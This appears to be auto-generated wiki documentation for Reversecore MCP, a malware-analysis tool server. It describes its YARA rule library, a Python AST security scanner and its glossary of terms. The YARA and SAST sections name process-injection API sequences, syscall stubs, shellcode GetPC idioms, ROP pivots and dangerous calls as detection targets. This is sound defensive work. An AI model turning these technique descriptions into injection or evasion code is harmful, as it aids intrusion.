- [tests/unit/tools/malware/test_ioc_tools.py](tests/unit/tools/malware/test_ioc_tools.py)
- [tests/unit/tools/malware/test_yara_tools.py](tests/unit/tools/malware/test_yara_tools.py)

</details>



## Purpose and Scope

This page details the structural layout, categorization, and execution semantics of the bundled YARA detection rule library located in the `rules/` directory of the Reversecore MCP repository. The YARA rule repository provides static pattern-matching signatures utilized across malware triage, exploit identification, and cryptographic primitive detection workflows. These rules are integrated directly with the MCP server via the `run_yara` tool implementation (`[reversecore_mcp/tools/malware/yara_tools.py:143-194]()`), supporting modular namespace imports, rule caching (`[reversecore_mcp/tools/malware/yara_tools.py:19-20]()`), and fallback compilation mechanisms.

Sources: `[reversecore_mcp/tools/malware/yara_tools.py:1-194]()`, `[tests/unit/tools/malware/test_yara_tools.py:1-196]()`

---

## 1. Master Index (`index.yar`) and Namespace Architecture

The entry point for the bundled rule library is the master import manifest (`rules/index.yar`). Rather than scanning files against monolithic rule files, Reversecore MCP employs a modular namespace structure where `index.yar` aggregates sub-categories using explicit `include` directives. 

When `run_yara` is invoked without a specific `rule_file` parameter, it resolves the root rules directory (`[reversecore_mcp/tools/malware/yara_tools.py:49-59]`) and compiles the ruleset as independent namespaces (`crypto`, `injection`, `exploits`, and `malware`), matching `KNOWN_CATEGORIES` (`[reversecore_mcp/tools/malware/yara_tools.py:22-22]()`).

```mermaid
graph TD
    Root["index.yar"] --> Crypto["crypto/ (AES, RC4, ChaCha, RSA, Hashes)"]
    Root --> Injection["injection/ (Hollowing, Reflective, APC, Syscalls)"]
    Root --> Exploits["exploits/ (Egghunter, Shellcode, ROP)"]
    Root --> Malware["malware/ (Behavioral Patterns, Packers)"]

    Crypto --> RunYara["run_yara() [reversecore_mcp/tools/malware/yara_tools.py:143]"]
    Injection --> RunYara
    Exploits --> RunYara
    Malware --> RunYara

    style Root fill:#f9f,stroke:#333,stroke-width:2px
    style RunYara fill:#bbf,stroke:#333,stroke-width:2px
```
*Figure 1: Natural Language Space to Code Entity Space mapping showing how the master rule index and rule directories feed into the `run_yara` execution engine.*

Sources: `[reversecore_mcp/tools/malware/yara_tools.py:1-194]`, `[tests/unit/tools/malware/test_yara_tools.py:1-196]`

---

## 2. Cryptographic Constants and Primitives (`crypto/`)

The `rules/crypto/` category isolates patterns associated with cryptographic algorithms, S-boxes, key schedules, and standard mathematical constants. Detecting these constants enables fast identification of custom or embedded crypto routines within packed or stripped binaries.

| Rule Sub-category | Target Constants / Patterns | Description |
|-------------------|-----------------------------|-------------|
| **AES** | Rijndael S-box, inverse S-box, `0x63, 0x7c, 0x77, 0x7b` | Detects standard AES lookup tables and round constant arrays (`Rcon`). |
| **RC4** | Key-scheduling algorithm (KSA) loops, state initialization arrays | Identifies RC4 initialization loops and byte-swap state initialization (`S[i] = i`). |
| **ChaCha / Salsa** | Sigma/tau constants (`expand 32-byte k`, `expand 16-byte k`) | Matches state initialization constant strings used in stream ciphers. |
| **RSA / ECC** | PEM headers, ASN.1 DER sequence tags for public/private keys, prime constants | Detects hardcoded RSA moduli, exponents (`0x010001`), and elliptic curve parameters. |
| **Hash Constants** | MD5 initialization vectors, SHA-256 K constants (`0x428a2f98`, etc.) | Flags standard hashing algorithm constant arrays. |

Sources: `[reversecore_mcp/tools/malware/yara_tools.py:22-22]`

---

## 3. Process Injection and Interception Techniques (`rules/injection/`)

The `rules/injection/` directory contains rules designed to flag API usage sequences, shellcode stubs, and memory manipulation patterns characteristic of process injection and privilege escalation.

* **Process Hollowing**: Detects combinations of `CreateProcess`, `ZwUnmapViewOfSection`, `VirtualAllocEx`, `WriteProcessMemory`, and `ResumeThread`.
* **Reflective DLL Injection**: Matches PE header parsing stubs, custom import address table (IAT) rebuilding loops, and section alignment byte sequences within ordinary memory blocks.
* **APC and Early Bird Injection**: Identifies calls to `QueueUserApc`, `NtQueueApcThread`, or thread creation flags targeting suspended processes prior to entrypoint execution.
* **Thread Hijacking**: Detects `SuspendThread`, `GetThreadContext`, `SetThreadContext`, and `ResumeThread` sequences.
* **Direct Syscalls**: Identifies hardcoded system call stubs (e.g., `mov r10, rcx; mov eax, 0x...; syscall`) utilized to bypass user-mode API hooking engines.

Sources: `[reversecore_mcp/tools/malware/yara_tools.py:22-22]`, `[scripts/test-all-mcp-tools.py:1-187]`

---

## 4. Exploit Heuristics and Shellcode Signatures (`rules/exploits/`)

The `rules/exploits/` category contains signatures targeting vulnerability exploitation primitives, heap grooming structures, and payload delivery mechanisms.

* **Egghunter Patterns**: Identifies memory scanning loops looking for unique tag prefixes (e.g., `W00tW00t` or custom 4-byte markers via `AccessViolation` handling or `NtDisplayString` checks).
* **Shellcode Heuristics**: Detects API hashing routines (ROR13, CRC32 hashing loops), position-independent code (PIC) prologues (e.g., `fldenv`, `fnstenv` GetPC idioms), and dynamic import resolution stubs.
* **ROP Pivots**: Identifies stack pivot instruction sequences (e.g., `xchg esp, eax`, `mov esp, ebp`, `pop esp`) used in Return-Oriented Programming chains.

Sources: `[reversecore_mcp/tools/malware/yara_tools.py:22-22]`

---

## 5. Malware Patterns and Behavioral Signatures (`rules/malware/`)

The `rules/malware/` category aggregates family-specific indicators, packer signatures, anti-analysis checks, and malicious behavioral patterns.

```mermaid
graph TD
    File["Target Binary File"] --> Validate["validate_file_path() [reversecore_mcp/tools/malware/yara_tools.py:173]"]
    Validate --> ImportCheck["Import yara [reversecore_mcp/tools/malware/yara_tools.py:176]"]
    ImportCheck --> Compile["yara.compile() / Cache Lookup [reversecore_mcp/tools/malware/yara_tools.py:133]"]
    Compile --> Match["rules.match(file_path, timeout) [reversecore_mcp/tools/malware/yara_tools.py:143]"]
    Match --> Format["_format_yara_match() [reversecore_mcp/tools/malware/yara_tools.py:62]"]
    Format --> Result["ToolResult (Success/Failure) [reversecore_mcp/core/result.py]"]

    style File fill:#f9f,stroke:#333,stroke-width:2px
    style Format fill:#bbf,stroke:#333,stroke-width:2px
    style Result fill:#f9f,stroke:#333,stroke-width:2px
```
*Figure 2: Execution data flow of YARA scanning within the `run_yara` pipeline, bridging invocation to structured JSON formatting via `_format_yara_match`.*

### Match Formatting and API Compatibility

The YARA tool integration handles both modern and legacy `yara-python` APIs within `_format_yara_match()` (`[reversecore_mcp/tools/malware/yara_tools.py:62-130]()`). The function normalizes rule hits, extracting matched strings, string identifiers, byte offsets, and hex-encoded payloads (`[reversecore_mcp/tools/malware/yara_tools.py:97-100]()`). If a rule match contains `None` offsets or non-bytes matched data, the formatting layer safely falls back to string conversion (`[reversecore_mcp/tools/malware/yara_tools.py:95-100]()`), ensuring robust output serialization for AI consumers.

Sources: `[reversecore_mcp/tools/malware/yara_tools.py:1-194]`, `[tests/unit/tools/malware/test_yara_tools.py:1-196]`

---

# Page: SAST Engine — Python AST Scanner and Rule Manager

# SAST Engine — Python AST Scanner and Rule Manager

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reversecore_mcp/core/evidence.py](reversecore_mcp/core/evidence.py)
- [reversecore_mcp/core/mitre_mapper.py](reversecore_mcp/core/mitre_mapper.py)
- [reversecore_mcp/core/report_generator.py](reversecore_mcp/core/report_generator.py)
- [reversecore_mcp/core/sast/python_ast_scanner.py](reversecore_mcp/core/sast/python_ast_scanner.py)
- [reversecore_mcp/core/sast/rule_manager.py](reversecore_mcp/core/sast/rule_manager.py)
- [reversecore_mcp/tools/analysis/string_verifier.py](reversecore_mcp/tools/analysis/string_verifier.py)
- [tests/unit/core/sast/test_python_ast_scanner.py](tests/unit/core/sast/test_python_ast_scanner.py)
- [tests/unit/core/sast/test_rule_manager.py](tests/unit/core/sast/test_rule_manager.py)
- [tests/unit/core/test_mitre_mapper.py](tests/unit/core/test_mitre_mapper.py)

</details>



## Purpose and Scope

The Static Application Security Testing (SAST) subsystem, located under `reversecore_mcp/core/sast/`, provides structural source code analysis for Python and other languages. Unlike naive regular expression scanners that frequently trigger on string literals, comments, or unexecuted invocations, the SAST engine parses source files into Abstract Syntax Trees (AST) via Python's built-in `ast` module [reversecore_mcp/core/sast/python_ast_scanner.py:10-11](). It evaluates semantic criteria such as keyword arguments (`shell=True` in subprocess calls or `Loader=yaml.SafeLoader`) to eliminate false positives. The subsystem is managed centrally by `SASTRuleManager`, which loads audit rules from YAML configurations [reversecore_mcp/core/sast/rule_manager.py:4-5](), and integrates directly with the `MITREMapper` engine for behavioral technique mapping [reversecore_mcp/core/mitre_mapper.py:4-5]().

---

## 1. SAST Subsystem Architecture and Data Flow

The SAST architecture coordinates rule loading, AST traversal, and pattern matching before forwarding enriched security findings to reporting and analysis pipelines.

```mermaid
graph TD
    subgraph "Rule Management"
        Config["Config (sast_rules_path)"] -->|Get Path| SRM["SASTRuleManager<br/>reversecore_mcp/core/sast/rule_manager.py"]
        YAML["default_rules.yaml"] -->|Fallback Load| SRM
        SRM -->|Parsed Rules| Rules["list[SASTRule]"]
    end

    subgraph "Scanning Engine"
        SourceCode["Python Source Code"] -->|String Input| PAS["PythonASTScanner<br/>reversecore_mcp/core/sast/python_ast_scanner.py"]
        Rules -->|Pass Rules| PAS
        PAS -->|Parse Tree| Tree["ast.parse()"]
        Tree -->|Visit Nodes| Visitor["SASTASTVisitor<br/>reversecore_mcp/core/sast/python_ast_scanner.py"]
    end

    subgraph "Mapping & Output"
        Visitor -->|Raw Findings| Findings["findings: list[dict[str, Any]]"]
        Findings -->|Indicators| Mapper["MITREMapper<br/>reversecore_mcp/core/mitre_mapper.py"]
        Mapper -->|Techniques| Report["EvidenceBasedReport<br/>reversecore_mcp/core/report_generator.py"]
    end
```

*Sources: [reversecore_mcp/core/sast/rule_manager.py:34-122](), [reversecore_mcp/core/sast/python_ast_scanner.py:30-124](), [reversecore_mcp/core/mitre_mapper.py:41-210]() *

---

## 2. Rule Management and YAML Configuration

The rule management layer is anchored by the `SASTRule` dataclass and the `SASTRuleManager` class [reversecore_mcp/core/sast/rule_manager.py:21-35](). Rules define patterns, languages, severities, match types (`regex` or `ast`), categories, and warning messages [reversecore_mcp/core/sast/rule_manager.py:22-31]().

### Key Classes and Functions

- `SASTRule`: Data structure representing an individual static analysis rule [reversecore_mcp/core/sast/rule_manager.py:21-32]().
- `SASTRuleManager`: Singleton manager (`rule_manager`) responsible for loading, caching, and querying security rules [reversecore_mcp/core/sast/rule_manager.py:34-35, 122]().
- `load_rules(self) -> None`: Resolves custom rule paths via `get_config().sast_rules_path`, falling back to the package-relative `default_rules.yaml` if custom files are missing or unreadable [reversecore_mcp/core/sast/rule_manager.py:41-95]().
- `get_rules_for_language(self, language: str) -> list[SASTRule]`: Filters rules by target language, normalizing common variants (e.g., `cpp`, `c++`, `h` mapped to `c`) [reversecore_mcp/core/sast/rule_manager.py:103-114]().

```mermaid
graph TD
    SRM_Init["SASTRuleManager.load_rules()"] --> CheckCustom["Check config.sast_rules_path"]
    CheckCustom -->|Exists| LoadCustom["Load YAML from Custom Path"]
    CheckCustom -->|Missing / Error| LoadDefault["Load YAML from default_rules.yaml"]
    LoadCustom --> ParseYAML["yaml.safe_load(f)"]
    LoadDefault --> ParseYAML
    ParseYAML --> Iterate["Iterate data['rules']"]
    Iterate --> Validate{"Valid ID & Pattern?"}
    Validate -->|Yes| Append["Append SASTRule"]
    Validate -->|No| Skip["Log Warning & Skip"]
    Append --> Cache["Store in self._rules"]
```

*Sources: [reversecore_mcp/core/sast/rule_manager.py:41-95]() *

---

## 3. Python AST Parsing and Structural Scanning

The `PythonASTScanner` leverages Python's abstract syntax tree to examine function invocation semantics rather than relying purely on substring matching [reversecore_mcp/core/sast/python_ast_scanner.py:109-124]().

### Key Classes and Functions

- `_resolve_name(expr: ast.expr) -> str | None`: Recursively resolves dotted attribute chains (e.g., transforming `os.system` or `subprocess.Popen` AST nodes into comparable string representations) [reversecore_mcp/core/sast/python_ast_scanner.py:19-27]().
- `SASTASTVisitor(ast.NodeVisitor)`: AST visitor inspecting `ast.Call` nodes against loaded rules [reversecore_mcp/core/sast/python_ast_scanner.py:30-38]().
- `visit_Call(self, node: ast.Call) -> None`: Evaluates function calls. It enforces contextual constraints:
  - Subprocess calls (`subprocess.Popen`, `subprocess.run`, etc.) are flagged **only** when `shell=True` is explicitly passed as a keyword argument [reversecore_mcp/core/sast/python_ast_scanner.py:53-68]().
  - YAML deserialization (`yaml.load`) is flagged unless `Loader=yaml.SafeLoader` (or `SafeLoader`) is specified [reversecore_mcp/core/sast/python_ast_scanner.py:70-81]().
  - General dangerous calls (`eval`, `exec`, `os.system`) match directly [reversecore_mcp/core/sast/python_ast_scanner.py:83-85]().
- `PythonASTScanner.scan(self, code: str, rules: list[SASTRule]) -> list[dict[str, Any]]`: Parses code via `ast.parse()`. Catches `SyntaxError` gracefully, logging a warning and returning an empty list to allow callers to fall back to regex scanning [reversecore_mcp/core/sast/python_ast_scanner.py:109-124]().

*Sources: [reversecore_mcp/core/sast/python_ast_scanner.py:19-124]() *

---

## 4. Integration with MITRE ATT&CK Mapping

Findings generated by the SAST engine map directly to MITRE ATT&CK techniques using the `MITREMapper` subsystem [reversecore_mcp/core/mitre_mapper.py:41-210]().

```mermaid
graph TD
    subgraph "Code Entity Space: SAST to MITRE Mapping"
        FindingsInput["Findings from PythonASTScanner"] -->|Extract Indicators| Mapper["MITREMapper.map_indicators()"]
        RulesDB["MITRE_MAPPING_RULES<br/>reversecore_mcp/core/mitre_mapper.py:55"] -->|Iterate MappingRule| MatchCheck{"Indicator Match?"}
        Mapper --> MatchCheck
        MatchCheck -->|Match Found| ScoreCalc["Calculate Confidence<br/>(base_confidence + boost)"]
        ScoreCalc --> TechObj["MITRETechnique<br/>reversecore_mcp/core/evidence.py"]
        TechObj --> ReportGen["MITREMapper.generate_mitre_report()"]
    end
```

*Sources: [reversecore_mcp/core/mitre_mapper.py:30-210](), [reversecore_mcp/core/sast/python_ast_scanner.py:109-124]() *

---

## 5. Testing and Resilience

The SAST engine is accompanied by unit test suites covering rule loading edge cases, custom YAML overrides, AST structural constraints, and error recovery:

- `tests/unit/core/sast/test_rule_manager.py`: Validates default rule loading, language normalization (`cpp` / `c++` / `h` to `c`), custom path overrides via `monkeypatch`, missing file fallbacks, and malformed YAML handling [tests/unit/core/sast/test_rule_manager.py:8-222]().
- `tests/unit/core/sast/test_python_ast_scanner.py`: Verifies `eval`/`exec` detection, conditional `shell=True` subprocess checks, `yaml.load` SafeLoader exception rules, and graceful `SyntaxError` recovery [tests/unit/core/sast/test_python_ast_scanner.py:61-138]().

*Sources: [tests/unit/core/sast/test_rule_manager.py:1-222](), [tests/unit/core/sast/test_python_ast_scanner.py:1-138]() *

---

# Page: Glossary

# Glossary

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.trivyignore](.trivyignore)
- [README.md](README.md)
- [docs/TOOLS.md](docs/TOOLS.md)
- [docs/benchmarks/profile_footprint.md](docs/benchmarks/profile_footprint.md)
- [docs/user-guide/cross-source-incident-reconstruction.md](docs/user-guide/cross-source-incident-reconstruction.md)
- [mcp-tools.json](mcp-tools.json)
- [pyproject.toml](pyproject.toml)
- [requirements-core.txt](requirements-core.txt)
- [requirements-dev.txt](requirements-dev.txt)
- [requirements-runtime.in](requirements-runtime.in)
- [requirements-runtime.txt](requirements-runtime.txt)
- [requirements.txt](requirements.txt)
- [reversecore_mcp/core/command_spec.py](reversecore_mcp/core/command_spec.py)
- [reversecore_mcp/core/config.py](reversecore_mcp/core/config.py)
- [reversecore_mcp/core/execution.py](reversecore_mcp/core/execution.py)
- [reversecore_mcp/core/incident_reconstruction.py](reversecore_mcp/core/incident_reconstruction.py)
- [reversecore_mcp/core/security.py](reversecore_mcp/core/security.py)
- [reversecore_mcp/prompts/__init__.py](reversecore_mcp/prompts/__init__.py)
- [reversecore_mcp/prompts/incident_reconstruction.py](reversecore_mcp/prompts/incident_reconstruction.py)
- [reversecore_mcp/setup.py](reversecore_mcp/setup.py)
- [reversecore_mcp/tools/common/__init__.py](reversecore_mcp/tools/common/__init__.py)
- [reversecore_mcp/tools/radare2/r2_session.py](reversecore_mcp/tools/radare2/r2_session.py)
- [reversecore_mcp/tools/report/__init__.py](reversecore_mcp/tools/report/__init__.py)
- [reversecore_mcp/tools/report/report_mcp_tools.py](reversecore_mcp/tools/report/report_mcp_tools.py)
- [reversecore_mcp/tools/report/report_tools.py](reversecore_mcp/tools/report/report_tools.py)
- [reversecore_mcp/tools/report/session.py](reversecore_mcp/tools/report/session.py)
- [reversecore_mcp/tools/report/vex_generator.py](reversecore_mcp/tools/report/vex_generator.py)
- [scripts/benchmark_profiles.py](scripts/benchmark_profiles.py)
- [scripts/check_api_schema.py](scripts/check_api_schema.py)
- [scripts/compile-requirements.sh](scripts/compile-requirements.sh)
- [tests/e2e/test_mcp_client_e2e.py](tests/e2e/test_mcp_client_e2e.py)
- [tests/fixtures/incident_reconstruction/multi_source_incident.json](tests/fixtures/incident_reconstruction/multi_source_incident.json)
- [tests/unit/ci/test_tool_catalog.py](tests/unit/ci/test_tool_catalog.py)
- [tests/unit/core/test_incident_reconstruction.py](tests/unit/core/test_incident_reconstruction.py)
- [tests/unit/core/test_protocol_posture.py](tests/unit/core/test_protocol_posture.py)
- [tests/unit/core/test_sandbox.py](tests/unit/core/test_sandbox.py)
- [tests/unit/core/test_tool_profiles.py](tests/unit/core/test_tool_profiles.py)
- [tests/unit/prompts/test_adversarial_prompts.py](tests/unit/prompts/test_adversarial_prompts.py)
- [tests/unit/tools/common/test_common_plugin.py](tests/unit/tools/common/test_common_plugin.py)
- [tests/unit/tools/radare2/test_r2_session.py](tests/unit/tools/radare2/test_r2_session.py)
- [tests/unit/tools/radare2/test_radare2_mcp_tools.py](tests/unit/tools/radare2/test_radare2_mcp_tools.py)
- [tests/unit/tools/report/test_report_mcp_tools.py](tests/unit/tools/report/test_report_mcp_tools.py)
- [tests/unit/tools/report/test_report_tools.py](tests/unit/tools/report/test_report_tools.py)
- [tests/unit/tools/report/test_session.py](tests/unit/tools/report/test_session.py)
- [tests/unit/tools/report/test_vex_generator.py](tests/unit/tools/report/test_vex_generator.py)
- [tool_manifest.json](tool_manifest.json)

</details>



## Purpose and Scope
This page provides definitions for codebase-specific terms, architectural jargon, abbreviations, and domain concepts utilized across Reversecore MCP. It serves as an authoritative reference for onboarding engineers, detailing how high-level security concepts map directly to underlying Python classes, modules, and execution pathways.

---

## 1. Protocol & Server Core

### MCP (Model Context Protocol) & FastMCP
* **Definition**: An open protocol created by Anthropic that standardizes how AI models connect to external data sources and execution tools. `FastMCP` is the high-level Python framework used to build and annotate MCP servers with automatic JSON schema generation from Python type hints.
* **Code Pointers**: `reversecore_mcp/server.py`, `tool_manifest.json` [tool_manifest.json:1-24]()

### ToolResult, ToolSuccess, & ToolError
* **Definition**: The standardized response contract returned by every Reversecore MCP tool. It encapsulates success status, structured payload data, pagination metadata, truncation metrics, and actionable recovery hints.
* **Code Pointers**: `mcp-tools.json` [mcp-tools.json:47-195](), `tool_manifest.json` [tool_manifest.json:25-173]()

### PluginLoader
* **Definition**: The subsystem responsible for discovering, filtering, and registering tool plugins into the `FastMCP` server instance based on the active configuration profile.
* **Code Pointers**: `reversecore_mcp/core/loader.py`, `scripts/benchmark_profiles.py` [scripts/benchmark_profiles.py:48-60]()

### Tool Profiles & Tiered Router Mode
* **Definition**: Modular configurations (`full`, `static`, `malware`, `forensics`, `vuln-research`, `tiered`) managed via `REVERSECORE_PROFILE`. Tiered Router mode minimizes LLM token overhead by exposing only 15 core tools and 3 router tools (`call_expert_agent`, `search_tools`, `execute_domain_tool`), invoking full domain toolsets on demand.
* **Code Pointers**: `scripts/benchmark_profiles.py` [scripts/benchmark_profiles.py:28-38](), `docs/benchmarks/profile_footprint.md` [docs/benchmarks/profile_footprint.md:10-20]()

### Progressive Disclosure
* **Definition**: An architectural pattern where heavy outputs (such as decompilation syntax trees or large memory dumps) return compact summaries with content identifiers, allowing the AI agent to page through specific facets incrementally rather than exhausting its token context window.
* **Code Pointers**: `docs/TOOLS.md` [docs/TOOLS.md:10-24](), `mcp-tools.json` [mcp-tools.json:115-183]()

```mermaid
graph TD
    A["Natural Language Prompt"] --> B["Tiered Router Mode"]
    B --> C["call_expert_agent"]
    B --> D["search_tools"]
    B --> E["execute_domain_tool"]
    C --> F["PluginLoader discover_plugins"]
    F --> G["Radare2ToolsPlugin"]
    G --> H["R2Session.run_command"]

    classDef default stroke:#000,fill:#fff;
```
*Sources: `scripts/benchmark_profiles.py`, `reversecore_mcp/core/loader.py`, `reversecore_mcp/tools/radare2/r2_session.py`*

---
## 2. Execution & Security Infrastructure

### R2Session & R2ConnectionPool
* **Definition**: `R2Session` manages an individual interactive `r2pipe` subprocess session tied to a specific binary target. `R2ConnectionPool` pools these sessions with LRU eviction and thread-safe locking to handle concurrent binary analysis requests safely.
* **Code Pointers**: `reversecore_mcp/tools/radare2/r2_session.py`

### SandboxExecutor & WorkspaceConfig
* **Definition**: `WorkspaceConfig` defines the root workspace directory for file operations (`REVERSECORE_WORKSPACE`). `SandboxExecutor` manages secure process isolation, distinguishing between local execution with privilege dropping and containerized execution (Docker host mode).
* **Code Pointers**: `reversecore_mcp/core/config.py` [reversecore_mcp/core/config.py:73-88]()

### CommandSpec, DANGEROUS_APIS, & ReDoS Protection
* **Definition**: `CommandSpec` validates shell and radare2 commands against strict regex patterns (`DANGEROUS_PATTERNS`) to prevent command injection. ReDoS protection ensures safe parsing of untrusted expressions.
* **Code Pointers**: `reversecore_mcp/core/command_spec.py`, `reversecore_mcp/core/config.py` [reversecore_mcp/core/config.py:121-160]()

### Sacred Provenance
* **Definition**: The design principle ensuring that every analysis artifact, IOC, and report cites its exact byte offset, file hash, and generating tool name, eliminating hallucinated findings.
* **Code Pointers**: `reversecore_mcp/tools/report/session.py`, `reversecore_mcp/core/incident_reconstruction.py`

```mermaid
graph TD
    A["Command Input"] --> B["CommandSpec Validation"]
    B --> C["DANGEROUS_PATTERNS Check"]
    C -->|Pass| D["SandboxExecutor Spawn"]
    C -->|Fail| E["Security Exception"]
    D --> F["WorkspaceConfig Path Validation"]
    F --> G["R2ConnectionPool / R2Session"]

    classDef default stroke:#000,fill:#fff;
```
*Sources: `reversecore_mcp/core/config.py`, `reversecore_mcp/core/command_spec.py`, `reversecore_mcp/tools/radare2/r2_session.py`*

---
## 3. Analysis Sessions, Workflow & Case Management

### AnalysisSession
* **Definition**: Tracks the complete lifecycle of a multi-tool investigation session (identified by `SES-XXXXXXXX`), storing associated metadata, findings, and timeline events.
* **Code Pointers**: `reversecore_mcp/tools/report/session.py`, `reversecore_mcp/tools/report/report_tools.py`

### EvidenceEntity, CorrelationStrength, & Incident Reconstruction
* **Definition**: `EvidenceEntity` normalizes disparate telemetry (binary sections, memory allocations, network streams, disk inodes) into unified data structures. `CorrelationStrength` scores relationships across entities to reconstruct cross-source security incidents.
* **Code Pointers**: `reversecore_mcp/core/incident_reconstruction.py`, `docs/user-guide/cross-source-incident-reconstruction.md`

### Evidence Escalation
* **Definition**: A multi-tiered verification pipeline progressing from static inspection and structural heuristics to taint analysis, symbolic execution, and dynamic verification.
* **Code Pointers**: `docs/TOOLS.md` [docs/TOOLS.md:10-44](), `reversecore_mcp/core/incident_reconstruction.py`

### Case State, Handoff Bundle, & Priority Queue
* **Definition**: Collaboration utilities that serialize active case state, package analyst findings into portable handoff bundles (`export_handoff_bundle`), and prioritize investigation targets using queue metadata.
* **Code Pointers**: `scripts/check_api_schema.py` [scripts/check_api_schema.py:22-30](), `reversecore_mcp/tools/common/__init__.py`

### Timestomping
* **Definition**: A forensic anomaly where file modification, access, or creation timestamps are artificially altered to conceal malicious activity, flagged during cross-source timeline correlation.
* **Code Pointers**: `reversecore_mcp/core/incident_reconstruction.py`

```mermaid
graph TD
    A["Multi-Source Telemetry"] --> B["EvidenceEntity Normalization"]
    B --> C["incident_reconstruction.py"]
    C --> D["CorrelationStrength Scoring"]
    D --> E["Discrepancy Detection Timestomping"]
    E --> F["AnalysisSession Report Generation"]

    classDef default stroke:#000,fill:#fff;
```
*Sources: `reversecore_mcp/core/incident_reconstruction.py`, `reversecore_mcp/tools/report/session.py`*

---
## 4. Threat Intelligence, Vulnerability & Hunting Subsystems

### CSAF VEX (Common Security Advisory Framework Vulnerability Exploitability Exchange)
* **Definition**: Standardized machine-readable documents generated to communicate whether software products are affected by specific vulnerabilities.
* **Code Pointers**: `reversecore_mcp/tools/report/vex_generator.py`

### TLP (Traffic Light Protocol) & IOC (Indicators of Compromise)
* **Definition**: TLP classifies sensitivity (RED, AMBER, GREEN, WHITE), while IOCs represent forensic artifacts (hashes, C2 domains, IP addresses) tracked across investigation sessions.
* **Code Pointers**: `reversecore_mcp/tools/report/session.py`, `reversecore_mcp/tools/report/report_tools.py`

### MITRE ATT&CK
* **Definition**: A globally accessible knowledge base of adversary tactics and techniques used to map discovered malware behaviors to standard enterprise attack matrices.
* **Code Pointers**: `reversecore_mcp/tools/report/report_tools.py`, `reversecore_mcp/core/sast/`

### Dormant Detector, Adaptive Vaccine, & CVE Hunter
* **Definition**: Specialized offensive security engines: `Dormant Detector` identifies hidden logic bombs, `Adaptive Vaccine` generates YARA signatures and binary patches, and `CVE Hunter` orchestrates hybrid fuzzing (AFL++ + angr) and crash triaging.
* **Code Pointers**: `pyproject.toml` [pyproject.toml:88-102](), `docs/TOOLS.md` [docs/TOOLS.md:32-42]()

---
## 5. Third-Party & Ecosystem Engine Libraries

### YARA & LIEF
* **Definition**: `YARA` provides pattern matching for malware rule detection. `LIEF` (Library to Instrument Executable Formats) parses, modifies, and abstracts PE, ELF, and Mach-O binary formats.
* **Code Pointers**: `pyproject.toml` [pyproject.toml:88-102](), `reversecore_mcp/tools/analysis/`

### Capstone, Keystone, & angr
* **Definition**: `Capstone` is a lightweight multi-architecture disassembly engine. `Keystone` is a lightweight multi-architecture assembler. `angr` is a binary analysis platform for symbolic execution, control flow graph recovery, and concolic testing.
* **Code Pointers**: `pyproject.toml` [pyproject.toml:21-33](), [pyproject.toml:88-102]()

### Volatility3 & Scapy
* **Definition**: `Volatility3` is a memory forensics framework for extracting digital artifacts from RAM dumps. `Scapy` is a packet manipulation library used for network PCAP analysis and stream reconstruction.
* **Code Pointers**: `pyproject.toml` [pyproject.toml:135-138](), `reversecore_mcp/tools/forensics/`

---
## 6. Supply Chain, CI/CD & Packaging

### SLSA, Cosign, & SBOM
* **Definition**: Supply chain security components: `SBOM` (Software Bill of Materials in CycloneDX/SPDX) lists dependencies, `Cosign` provides keyless container image signing, and `SLSA` guarantees verifiable build provenance.
* **Code Pointers**: `pyproject.toml` [pyproject.toml:144-167]()

### OCI Image & ClusterFuzzLite
* **Definition**: `OCI Image` refers to container images published to registries (`ghcr.io/sjkim1127/reversecore_mcp`), and `ClusterFuzzLite` provides continuous fuzzing integration within the CI/CD pipeline.
* **Code Pointers**: `.github/workflows/main.yml`, `pyproject.toml` [pyproject.toml:144-167]()